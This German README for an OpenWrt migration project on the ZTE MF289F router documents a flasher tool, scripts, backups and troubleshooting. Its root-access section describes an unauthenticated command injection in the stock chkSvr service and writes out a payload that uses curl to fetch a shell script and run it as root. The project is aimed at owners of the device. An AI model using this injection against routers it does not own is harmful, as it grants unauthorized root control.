# ZTE MF289F Ver.A(T2): OpenWrt-Anleitung & Flasher ohne UART

English version & full technical guides: [README.md](README.md)

Praxisgetesteter Software-Umstieg in zwei Stufen von der Vodafone-DE-Originalfirmware "CR_VDFDEMF289FV1.0.0B08" auf Linux 3.14.77 zu dauerhaftem OpenWrt auf dem ZTE MF289F Ver.A(T2), ohne UART-Adapter, ohne Löten und ohne Öffnen des Gehäuses.

Für eine serielle Wiederherstellung oder andere Länder-Firmwares findest du die klassische 3,3-V-UART-Anleitung im OpenWrt-Wiki: [openwrt.org/toh/zte/mf289f](https://openwrt.org/toh/zte/mf289f).

## Kompatibilität

| Variante / Firmware | Status | Hinweis |
|---|---|---|
| Vodafone DE "CR_VDFDEMF289FV1.0.0B08" auf Ver.A(T2) | **Getestet** | Live auf echter Hardware mit OpenWrt 25.12.6 und 24.10.8 durchgeprüft |
| Vodafone DE "CR_VDFDEMF289FV1.0.0B08" auf Ver.A(T1) | **Ungetestet** | OpenWrt unterstützt T1 und T2 im selben Image und das Backup-Audit erkennt T1, der softwareseitige Umstieg wurde aber noch nicht auf einem T1-Gerät getestet |
| Andere Vodafone-DE-Versionen wie B05, B07 oder B09 | **Durch Schutzprüfung blockiert** | Das Tool liest zuerst `cr_version` über den nur lesenden chkSvr-Opcode 0xe6 und bricht sicher ab, falls der Wert nicht exakt "CR_VDFDEMF289FV1.0.0B08" ist |
| Andere Länder-Firmwares wie Vodafone IT, Elisa, Three oder Telekom | **Nicht unterstützt** | Regionale Firmwares weichen ab; nutze dafür die [OpenWrt-Wiki-Anleitung per 3,3-V-UART und TFTP](https://openwrt.org/toh/zte/mf289f) |

Die Hardware-Revision steht auf dem Aufkleber an der Unterseite des Routers, und die Firmwareversion lässt sich in der Original-Oberfläche unter http://192.168.0.1 nachsehen. Auch die Verbindungsprüfung in mf289f-flasher liest nur und fährt ausschließlich bei exakt "CR_VDFDEMF289FV1.0.0B08" fort.

Wenn du ein Ver.A(T1)-Gerät mit B08 besitzt oder den Flasher unter Windows bzw. macOS nutzt, hilft ein kurzes Feedback mit der Read-only-Prüfausgabe oder dem Ergebnis als [GitHub-Issue](https://github.com/synistr/zte-mf289f-openwrt/issues), die getestete Abdeckung zu erweitern.

## Vorab lesen

> [!CAUTION]
> Das Flashen von Router-Firmware birgt immer das Risiko eines Bricks. Ohne einen 3,3-V-UART-Adapter kannst du den Router nicht selbst wiederherstellen, falls etwas schiefgeht.
>
> Die MTD-Nummerierung ist gegenüber dem ZTE MF286D invertiert: Auf mtd9 liegt die WLAN-Kalibrierung "0:ART" und erst auf mtd17 das System rootfs. Wenn du manuell statt mit der App arbeitest, übertrage niemals MF286D-Befehle auf einen MF289F. Der Flasher prüft das automatisch und erstellt vor jedem Schreibvorgang ein Vollbackup aller 20 Partitionen.

Wichtig für den Ablauf:

- **Internet nur für Schritt 1:** Führe Schritt 1 aus, solange dein PC Internetzugang hat, damit der Flasher das offizielle initramfs laden und ein eigenes sysupgrade-Image über OpenWrt Attended Sysupgrade bauen kann. Die Schritte 2 bis 4 brauchen nur noch eine direkte Verbindung zum MF289F.
- **Ethernet-Kabel für Schritt 4:** Halte ein Ethernet-Kabel für den LAN-Port bereit. Für PCs oder Laptops ohne LAN-Anschluss gibt es optional den Buildroot-WLAN-Workflow in [prepare_initramfs_wifi_files.sh](scripts/prepare_initramfs_wifi_files.sh) und [build-wifi-initramfs.yml](.github/workflows/build-wifi-initramfs.yml).
- **OpenWrt-Version:** OpenWrt 25.12.6 ist der Standard im Flasher, und OpenWrt 24.10.8 ist als Alternative wählbar.

## Schnellstart mit mf289f-flasher

Am einfachsten läuft der gesamte Ablauf über das plattformübergreifende Go-Tool in [flasher/README.md](flasher/README.md). Eine einzige statische Datei bündelt den bestätigten chkSvr-Root-Exploit, Offline-FIT- und SquashFS-Prüfungen, automatisches 20-Partitionen-Vollbackup samt Audit, das eingebettete Skript router_stage1_initramfs.sh, die Stage-2-Installation per SSH und den 4-Kern-Geschwindigkeits-Fix.

Du kannst zwischen der lokalen Browser-Oberfläche und dem geführten Terminal-Wizard wählen, jeweils auf Deutsch und Englisch und mit exakt denselben Go-Sicherheitsprüfungen. Auf Stock Vodafone DE B08 sind weder ein SSH-Server noch eine manuell geöffnete Root-Shell nötig.

![mf289f-flasher Web-UI](assets/webui-de.png)

### Fertige Datei herunterladen

Vorkompilierte statische Dateien für Windows x64 und ARM64, macOS Apple Silicon und Intel sowie distributionsunabhängiges Linux x86_64 und ARM64 liegen samt SHA256SUMS auf der [GitHub-Releases](https://github.com/synistr/zte-mf289f-openwrt/releases/latest)-Seite; eine Übersicht zeigt [alle Releases](https://github.com/synistr/zte-mf289f-openwrt/releases). Das ist der empfohlene Einstieg.

Unter macOS und Linux die heruntergeladene Datei ausführbar machen und starten:

```bash
chmod +x mf289f-flasher-*

# Geführte Browser-Oberfläche (Standard)
./mf289f-flasher-*

# Geführter Terminal-Ablauf mit denselben Prüfungen
./mf289f-flasher-* wizard
```

Unter Windows einfach mf289f-flasher-windows-amd64.exe per Doppelklick starten, oder in PowerShell `.\mf289f-flasher-windows-amd64.exe wizard` ausführen.

### Hinweise zum ersten Start nach Betriebssystem

- **Windows SmartScreen:** Weil die fertigen Dateien nicht code-signiert sind, zeigt SmartScreen unter Umständen "Der Computer wurde durch Windows geschützt" an. Prüfe zuerst SHA256SUMS und klicke dann auf **Weitere Informationen** und **Trotzdem ausführen**.
- **Windows Defender Firewall:** In Schritt 2 und 3 öffnet der Flasher kurzzeitig einen lokalen HTTP-Listener, damit der Router Ausgaben und Backups zurücksenden kann. Erlaube bei der Abfrage den Zugriff im **Privaten Netzwerk**. Falls Windows die Router-Verbindung als **Öffentliches Netzwerk** einstuft, stelle sie auf **Privat** um oder erlaube die Abfrage, sonst läuft der Callback in einen Timeout.
- **macOS Gatekeeper:** Downloads von GitHub erhalten ein Quarantäne-Attribut. Nach Prüfung der SHA256SUMS entfernst du es mit:
  ```bash
  xattr -d com.apple.quarantine ./mf289f-flasher-*
  ```
- **Linux-Firewall:** Schritt 2 und 3 nutzen kurzlebige zufällige Ports für den HTTP-Rückkanal des Routers, die aktive Host-Firewalls sonst still verwerfen. Bei aktivem ufw oder firewalld die Stock-IP des Routers während der Migration zulassen, etwa mit `sudo ufw allow from 192.168.0.1`, und die Regel danach wieder mit `sudo ufw delete allow from 192.168.0.1` entfernen.
- **Getestete Host-Systeme:** Die Live-Migrationen wurden direkt von Linux aus geprüft. Die Windows- und macOS-Dateien werden aus derselben Pure-Go-Codebasis per CI gebaut und getestet.

### Selbst aus dem Quellcode bauen

Benötigt Go 1.26 oder neuer:

```bash
cd flasher
CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o mf289f-flasher ./cmd/mf289f-flasher

# Geführte Browser-Oberfläche (Standard)
./mf289f-flasher

# Geführter Terminal-Ablauf mit denselben Prüfungen
./mf289f-flasher wizard
```

Einzelne Go-Unterbefehle wie `root`, `backup`, `stage1`, `stage2`, `verify-initramfs`, `verify-sysupgrade` und `audit-backup` sind in [flasher/README.md](flasher/README.md) beschrieben.

### Lieber minimale, schnell prüfbare Skripte?

Du musst das Go-Tool nicht verwenden. Der gesamte Umstieg funktioniert ebenso komplett über vier kurze, eigenständige Skripte mit rund 850 Zeilen insgesamt, die nur die Python-Standardbibliothek, POSIX sh und u-boot-tools benötigen:

- [verify_initramfs.sh](scripts/verify_initramfs.sh) und [verify_sysupgrade.py](scripts/verify_sysupgrade.py): Offline-Prüfung von FIT-Header und SquashFS für U-Boot 2012.07.
- [mf289f_root.py](scripts/mf289f_root.py): Binärsicherer Root-Befehlshelfer über chkSvr 0xd1 für MTD- und UBI-Prüfung, das komplette 20-Partitionen-Backup und den Start von Stage 1.
- [router_stage1_initramfs.sh](scripts/router_stage1_initramfs.sh): Stage-1-Skript auf dem Router für ubi0_0 mit Read-only-Preflight, RAM-Backup, dreifacher MD5-Prüfung und automatischem Rollback.

Alle fertigen Befehle für den manuellen Ablauf stehen Schritt für Schritt in [01-hardware-mtd-and-backup.md](guides/01-hardware-mtd-and-backup.md) und [02-openwrt-installation.md](guides/02-openwrt-installation.md).

## So funktioniert der Root-Zugriff auf der Originalfirmware

Die App braucht kein Router-Passwort und keinen SSH-Server. Sie nutzt denselben bestätigten Weg über den werkseitigen chkSvr-Dienst wie [mf289f_root.py](scripts/mf289f_root.py):

1. Auf Vodafone DE B08 lauscht chkSvr ohne Authentifizierung auf TCP 3535. Die App fragt zuerst mit dem nur lesenden Opcode 0xe6 die Firmwareversion ab und fährt nur bei exakt "CR_VDFDEMF289FV1.0.0B08" fort.
2. Der Handler 0xd1 setzt Nutzereingaben ungefiltert in `dd if=/dev/mtd6 of=/var/dump.bin bs=<eingabe> count=1` ein und übergibt die Zeile an eine Shell.
3. Die App sendet eine kurze Payload wie `x;curl 192.168.0.2:<port>|sh;#`. Das ungültige `bs=x` lässt dd abbrechen, bevor Flash oder eine Dump-Datei geöffnet wird. Das Semikolon startet danach curl, und `#` kommentiert den angehängten Rest aus.
4. Über curl wird ein temporäres Skript vom PC geladen und im chkSvr-Kontext als Root mit uid 0 ausgeführt. Das Skript überträgt Ausgabe und Exit-Code binärsicher zurück an einen temporären HTTP-Listener auf dem PC, geschützt durch ein zufälliges Token sowie MD5- und SHA-256-Prüfungen. Danach wird der Listener geschlossen, und auf dem Router wird kein dauerhafter Dienst installiert.

Die technische Herleitung mit Request- und Response-Größen, dem 80-Byte-Limit und dem SIGPIPE-sicheren Stage-1-Ablauf steht in [02-openwrt-installation.md](guides/02-openwrt-installation.md). Die vollständige Implementierung liegt in [stockroot.go](flasher/internal/stockroot/stockroot.go).

## Geprüfte Hardware und Ergebnis

| Punkt | Geprüfter Stand |
|---|---|
| Hardware | ZTE MF289F Ver.A(T2), Qualcomm IPQ4019, 256 MiB RAM, 2 MiB SPI-NOR + 128 MiB SPI-NAND |
| WLAN-Radios | 2,4 GHz mit `bmi-board-id=20` und 5 GHz mit `bmi-board-id=21` auf internem IPQ4019, 2x2 MIMO |
| Internes Modem | Qualcomm Snapdragon X24, USB-ID 19d2:1432, `/dev/cdc-wdm0`, wwan0, `/dev/ttyUSB0` bis `/dev/ttyUSB2` |
| Originalfirmware | Vodafone DE "CR_VDFDEMF289FV1.0.0B08", Linux 3.14.77, U-Boot 2012.07 |
| Unterstützte OpenWrt-Versionen | OpenWrt 25.12.6 als live getesteter Standard im Flasher, sowie OpenWrt 24.10.8 Build r29233-443ec4032a auf Linux 6.6.144 als Alternative |
| Finales UBI-Layout auf mtd17 | ubi0_0 kernel 3,2 MiB, ubi0_1 rootfs 5,4 MiB, ubi0_2 rootfs_data 16,4 MiB, ca. 12,6 MiB frei auf overlay |
| Geprüfte Funktionen | Dualband-WLAN beim ersten Start, QMI-Dual-Stack-LTE, LuCI HTTPS, SSH, owut, Watchcat, 4-Kern-IRQ/RPS-Tuning |

Alle Angaben wurden auf einem realen Ver.A(T2)-Gerät geprüft.

## Ablauf im Überblick

```text
1. Offline-Vorbereitung
   Offizielles initramfs-zImage.itb prüfen
   Eigenes squashfs-sysupgrade.bin erstellen und prüfen

2. Automatischer Root-Zugriff und Vollbackup
   CR_VDFDEMF289FV1.0.0B08 per chkSvr 0xe6 prüfen, dann bestätigte 0xd1-Injection nutzen
   /proc/mtd prüfen: mtd9 = 0:ART, mtd17 = rootfs
   mtd0..mtd7 per mtdblock und mtd8..mtd19 per nanddump --bb=padbad sichern
   Rohes FIT-Magic 0xd00dfeed im Stock-Kernel prüfen (Secure Boot AUS)

3. Stage 1: temporäres OpenWrt-initramfs in ubi0_0
   router_stage1_initramfs.sh aktualisiert nach Preflight und RAM-Backup nur ubi0_0
   3x MD5-Prüfung und automatischer Rollback bei Fehlern; ubi_rootfs bleibt unberührt

4. Stage 2: dauerhaftes OpenWrt über LAN an 192.168.1.1
   ath10k-Radios und X24-Modem unter /dev/cdc-wdm0 prüfen
   ubirmvol /dev/ubi0 -N ubi_rootfs
   sysupgrade -T /tmp/openwrt-sysupgrade.bin
   sysupgrade -n /tmp/openwrt-sysupgrade.bin

5. Abschluss
   Root-Passwort setzen, QMI-LTE einrichten, 4-Kern-IRQ/RPS-Tuning aktivieren, Backup sichern
```

Nach dem Flash leuchten **Power** und **Network** dauerhaft, während die **WLAN**-LED im Leerlauf aus bleibt. Das ist unter OpenWrt normal, weil die WLAN-LED erst bei Datenverkehr blinkt.

## Fehlerbehebung, Wiederherstellung und Support

- **Prüfung oder Backup hängt oder läuft in einen Timeout:** Meist blockiert eine lokale Firewall, ein VPN oder ein zweiter Netzwerkadapter den temporären HTTP-Callback vom Router zum PC. VPN vorübergehend trennen, den Callback in der Firewall zulassen — unter Windows im **Privaten Netzwerk**, unter Linux etwa mit `sudo ufw allow from 192.168.0.1` — oder die eigene 192.168.0.x-Adresse explizit mit `--local-ip` übergeben.
- **192.168.1.1 nach dem Stage-1-Neustart nicht erreichbar:** 60 bis 90 Sekunden abwarten und sicherstellen, dass das Ethernet-Kabel im **LAN**-Port statt im **WAN**-Port steckt. Im Zweifel einfach die andere Buchse auf der Rückseite testen.
- **Meldung "Nicht unterstützte Firmware":** Wenn die nur lesende `cr_version`-Prüfung deinen Router ablehnt, umgeh sie nicht. Dieser Weg ist ausschließlich für Vodafone DE "CR_VDFDEMF289FV1.0.0B08" bestätigt.
- **Stage 1 sicher zurückgesetzt mit Exit-Code 31:** Der Original-Kernel wurde Byte-für-Byte aus dem RAM wiederhergestellt und geprüft, dein Router ist also sicher zurück auf Stock-Firmware. Prüfe zuerst Router-Ausgabe und Speicherstatus per `./mf289f-flasher root 'ubinfo -a; dmesg | tail -n 40'`, bevor du normal auf Stock bleibst, neu startest oder erneut testest.
- **Stage-1-Rollback fehlgeschlagen mit Exit-Code 32:** **Den Router nicht neu starten und nicht vom Strom trennen.**
  - Folge dem Hinweisbanner bzw. der CLI-Ausgabe, um `/tmp/stock_kernel_backup.bin` per `./mf289f-flasher root` manuell wiederherzustellen, solange das System noch läuft.
  - Für die Live-Auswertung sammle die komplette Ausgabe von `ubinfo -a`, `dmesg` und `/proc/mtd` zusammen mit der Partitionstabelle aus [01-hardware-mtd-and-backup.md](guides/01-hardware-mtd-and-backup.md) und geh sie mit einem starken Coding-/Reasoning-Modell durch, oder frag per [GitHub-Issue](https://github.com/synistr/zte-mf289f-openwrt/issues), im [OpenWrt-Forum](https://forum.openwrt.org/) oder im [OpenWrt-Live-Chat über Matrix und IRC](https://openwrt.org/contact) nach.
  - Prüfe jeden Schreibbefehl selbst, damit mtd9 "0:ART" und mtd17 "rootfs" bleibt.
- **Zurück zur Originalfirmware:** Einen automatisierten Rückweg auf Stock-Firmware gibt es nicht, weil chkSvr nur auf der Vodafone-Originalfirmware existiert und unter OpenWrt fehlt. Da OpenWrt Bootloader, Kalibrierung, MAC, Konfiguration und Stock-Web-UI unberührt lässt, liefert dein 20-Partitionen-Vollbackup alle Dateien für eine manuelle Wiederherstellung.
- **Wiederherstellung bei Brick:** Startet der Router nach einem fehlgeschlagenen Flash nicht mehr, ist ein 3,3-V-UART-Adapter nach der [OpenWrt-Wiki-Anleitung](https://openwrt.org/toh/zte/mf289f) nötig, wobei das direkte Flashen von OpenWrt meist einfacher ist als der Rückweg auf Stock.
- **Sonderfälle und Hilfe:** Öffne ein [GitHub-Issue](https://github.com/synistr/zte-mf289f-openwrt/issues) mit dem passenden Log-Auszug, oder frag im [OpenWrt-Forum](https://forum.openwrt.org/) bzw. im [OpenWrt-Live-Chat über Matrix und IRC](https://openwrt.org/contact) nach. Lade niemals mtd09.bin, mtd10.bin oder mtd12.bin hoch, da sie gerätespezifische Kennungen und Zugangsdaten enthalten.

## Übersicht aller Dateien

### Anleitungen

1. [01-hardware-mtd-and-backup.md](guides/01-hardware-mtd-and-backup.md): Hardware-Unterschiede, komplette mtd0-bis-mtd19-Tabelle, Vollbackup und Offline-Prüfungen für U-Boot 2012.07 und Secure Boot.
2. [02-openwrt-installation.md](guides/02-openwrt-installation.md): Geprüfte Images vorbereiten, warum ein direkter Single-Stage-Flash aus Stock-Linux 3.14.77 sauber scheitert, und der Ablauf in zwei Stufen.
3. [03-wifi-lte-and-post-install.md](guides/03-wifi-lte-and-post-install.md): Erstlogin, LED-Bedeutungen, QMI-Dual-Stack-LTE, WLAN und Multi-SSID, Watchcat-Reconnect, 4-Kern-Tuning und Sicherung.
4. [04-pitfalls-and-lessons-learned.md](guides/04-pitfalls-and-lessons-learned.md): Technische Analyse aller gefundenen Fehlerbilder, Ursachen und Schutzmechanismen.

### Tools, Skripte und Vorlagen

| Pfad | Zweck |
|---|---|
| [flasher/](flasher/README.md) | Plattformübergreifende Pure-Go-App mf289f-flasher mit lokaler Web-UI, geführtem CLI-Wizard, automatischem chkSvr-Root-Zugriff, Einzelbefehlen und Offline-Prüfern |
| [scripts/mf289f_root.py](scripts/mf289f_root.py) | Eigenständiger binärsicherer Root-Befehlshelfer mit exakter 0xd1-Payload, Direktmodus und optionalem SSH-Relay |
| [scripts/router_stage1_initramfs.sh](scripts/router_stage1_initramfs.sh) | Stage-1-Skript auf dem Router für ubi0_0 mit Preflight, RAM-Backup, dreifacher MD5-Prüfung und Auto-Rollback |
| [scripts/verify_initramfs.sh](scripts/verify_initramfs.sh) | Striktes Host-Prüfskript für initramfs-zImage.itb, das sha256 und externe ramdisk-1-Overlays wie Go ablehnt |
| [scripts/verify_sysupgrade.py](scripts/verify_sysupgrade.py) | Offline-Prüfskript für squashfs-sysupgrade.bin |
| [scripts/prepare_initramfs_wifi_files.sh](scripts/prepare_initramfs_wifi_files.sh) | Erzeugt das Buildroot-Overlay für ein optionales Setup-WLAN-initramfs ohne FIT-ramdisk-1 |
| [.github/workflows/build-wifi-initramfs.yml](.github/workflows/build-wifi-initramfs.yml) | Optionaler GitHub-Actions-Workflow für ein sauberes Setup-WLAN-initramfs, direkt nutzbar in der Web-UI oder per `wizard --initramfs` |
| [templates/openwrt-25.12-addon-packages.txt](templates/openwrt-25.12-addon-packages.txt) | Zusatzpakete zum Anhängen im OpenWrt Firmware Selector für OpenWrt 25.12.x mit apk |
| [templates/openwrt-24.10.8-packages.txt](templates/openwrt-24.10.8-packages.txt) | Vollständiges Fallback-Paketprofil für OpenWrt 24.10.8 mit opkg |
| [templates/99-asu-defaults.sh](templates/99-asu-defaults.sh) | Race-freies First-Boot-WLAN-Skript |
| [templates/mf289f-tune-irq.sh](templates/mf289f-tune-irq.sh) | 4-Kern-IRQ- und RPS-Tuning für IPQ4019, im Test von ~100 auf ~369 Mbit/s |
| [templates/lte-reconnect.sh](templates/lte-reconnect.sh) | Watchcat-Skripthelfer für sauberen QMI-LTE-Reconnect |
| [.github/workflows/ci.yml](.github/workflows/ci.yml) | GitHub-Actions-CI für Go-Tests, Skriptprüfungen und Cross-Builds |
| [.github/workflows/release-flasher.yml](.github/workflows/release-flasher.yml) | GitHub-Actions-Release-Workflow für Windows-, macOS- und Linux-Dateien |
| [LICENSE](LICENSE) | MIT-Lizenz |

Dieses Repository richtet sich an Eigentümer, die ihre eigene ZTE-MF289F-Hardware warten oder auf OpenWrt umstellen möchten.
